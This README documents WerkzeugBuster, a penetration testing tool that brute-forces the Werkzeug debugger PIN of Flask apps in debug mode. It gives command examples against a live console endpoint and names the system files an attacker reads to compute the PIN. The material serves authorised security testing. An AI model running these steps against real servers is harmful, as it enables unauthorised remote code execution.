# WerkzeugBuster

[![License: MIT](https://img.shields.io/badge/License-MIT-g.svg)](https://opensource.org/licenses/MIT)

**WerkzeugBuster** is an open-source tool to generate and test Werkzeug debugger PIN and cookies.  
It helps penetration testers and security researchers to exploit misconfigured Flask applications running in debug mode by brute-forcing the secret debugger PIN using known or guessed system values.

The famous Werkzeug debugger PIN vulnerability can still be found in real-world applications. **WerkzeugBuster** automates the generation of possible PINs and can directly tests them against a live console endpoint.

## Features

- Generates PINs using the current (SHA1) or old (MD5) hashing method
- Supports brute-forcing multiple usernames, paths, node UUIDs and machine IDs
- Built-in lists for common `modname` and `appname` values (try with `--modall` / `--appall`)
- Outputs results to console or a CSV file
- Directly tests generated cookies against a live Werkzeug console URL
- Custom headers and proxy support for testing or debugging
- Automatically converts MAC addresses to integer UUIDs (`-n '00:0c:29:6f:c1:dc'` is equal to `-n 52234797532`)

## Installation

```bash
git clone https://github.com/sk0x/WerkzeugBuster.git
cd WerkzeugBuster
# No external dependencies – only standard library + requests
pip install requests
chmod +x werkzeugbuster.py
./werkzeugbuster.py
```
## Usage
### Basic Command-Line Options
|Option|Description|
|--|--|
| `-u, --username` | Comma-separated usernames (e.g. `root,www-data`) – **required** |
| `-p, --path` | Comma-separated Flask app paths (e.g. `/var/lib/python3.12/site-packages/flask/app.py,/usr/local/lib/python3.5/dist-packages/flask/app.py`) – **required** |
| `-n, --nodeuuid` | Comma-separated node UUIDs as integers or in MAC format (e.g. `'00:0c:29:6f:c1:dc',52234797532`) – **required** |
| `-m, --machineid` | Comma-separated machine IDs – **required** |
| `--old` | Use the old vulnerable MD5 + `"shittysalt"` method |
| `--modall` | Try all known modname values (`flask.app`, `werkzeug.debug`) |
| `--appall` | Try all known appname values (`Flask`, `wsgi_app`, `DebuggedApplication`) |
| `--url` | Werkzeug console URL to test generated cookies (e.g. `https://target/app/console`) |
| `-H, --header` | Add custom header (*repeatable*), e.g. `-H "User-Agent: Mozilla"` |
| `-x, --proxy` | Use HTTP proxy (e.g. `-x http://127.0.0.1:8080`)|
| `-o, --outputfile` | Save all generated columns / rows to a CSV file |
| `-v` | Verbose output (shows all columns) |

### Example 1: Generate PINs / Cookies with default `modname` and `appname`
```bash
./werkzeugbuster.py \
	-u 'root,www-data' \
	-p '/var/lib/python3.12/site-packages/flask/app.py' \
	-n '00:0c:29:6f:c1:dc' \
	-m 'ed5b159560f54721827644bc9b220d00webserivce0'
```
### Example 2: Brute-force with common mod/app names and save to CSV
```bash
./werkzeugbuster.py \
	--modall --appall \
	-u 'admin,www-data' \
	-p '/var/lib/python3.12/site-packages/flask/app.py' \
	-n 52234797532 \
	-m 'ed5b159560f54721827644bc9b220d00webserivce0' \
	-o candidates.csv
```

### Example 3: Directly test cookies against a live console (most common use-case)
```bash
./werkzeugbuster.py \
	-u 'www-data' \
	-p '/var/lib/python3.12/site-packages/flask/app.py' \
	-n 52234797532 \
	-m 'ed5b159560f54721827644bc9b220d00webserivce0' \
	--url https://target/app/console \
	-x http://127.0.0.1:8080
```

If a valid PIN is found, the tool immediately prints it and stops:
```
PIN             Cookie                          Cookie Value
438-227-236     __wzd1026e3b25afe018bb3f7       1763731100|f947dd65e7a6
458-174-801     __wzd2d071e93d8142c6ce5cf       1763731100|272ec7d11915
132-824-268     __wzd3d31b9efd7e3d6f673f9       1763731100|66c2f8bf78c3
103-726-569     __wzd8e526d8d074e752d31a0       1763731100|918fd7496e75
144-299-884     __wzdc30213f08949109cb8de       1763731100|609428073825
116-650-007     __wzd8a6e103dd7b7436863fb       1763731100|8abfcf571b23

* Valid PIN/Cookie found!
PIN             Cookie                          Cookie Value
132-824-268     __wzd3d31b9efd7e3d6f673f9       1763731100|66c2f8bf78c3
```

## How the Werkzeug PIN Works
The debugger PIN is generated from:
-   **Public values**: 
	- `username`: The user how started the flask app. Most likely found in `/proc/self/environ`.
	- `modname`: This variable in most cases is set to `flask.app`. Another possible value might be `werkzeug.debug`.
	- `appname`: Oftentimes this will be `Flask`, but there might be deviations like `wsgi_app` or `DebuggedApplication`. 
	- Flask app path: If not already exposed in the debugger's trace, possible values are `/var/lib/python3.12/site-packages/flask/app.py`, `/usr/local/lib/python3.5/dist-packages/flask/app.py`, `/app/venv/lib/python3.10/site-packages/flask/app.py`, ...
-   **Private values**:
	- `nodeuuid`: Get active network interface from `/etc/network/interfaces` or `/proc/net/arp`. Read MAC from `/sys/class/net/<IF>/address`.
	- `machineid`: Combination of `/etc/machine-id` **or** `/proc/sys/kernel/random/boot_id` and `/proc/self/cgroup` (everything after the last `/`).

More resources:
- https://github.com/pallets/werkzeug/blob/main/src/werkzeug/debug/__init__.py
- https://blog.gregscharf.com/2023/04/09/lfi-to-rce-in-flask-werkzeug-application/
- https://www.daehee.com/blog/werkzeug-console-pin-exploit
- https://ctftime.org/writeup/17955

## Legal Notice
This tool is intended for **authorized** security testing only.  
Using it against systems you do not own or do not have explicit permission to test is **illegal**.

## Contributing
Contributions, bug reports, and pull requests are welcome! Feel free to open an issue or submit a PR.
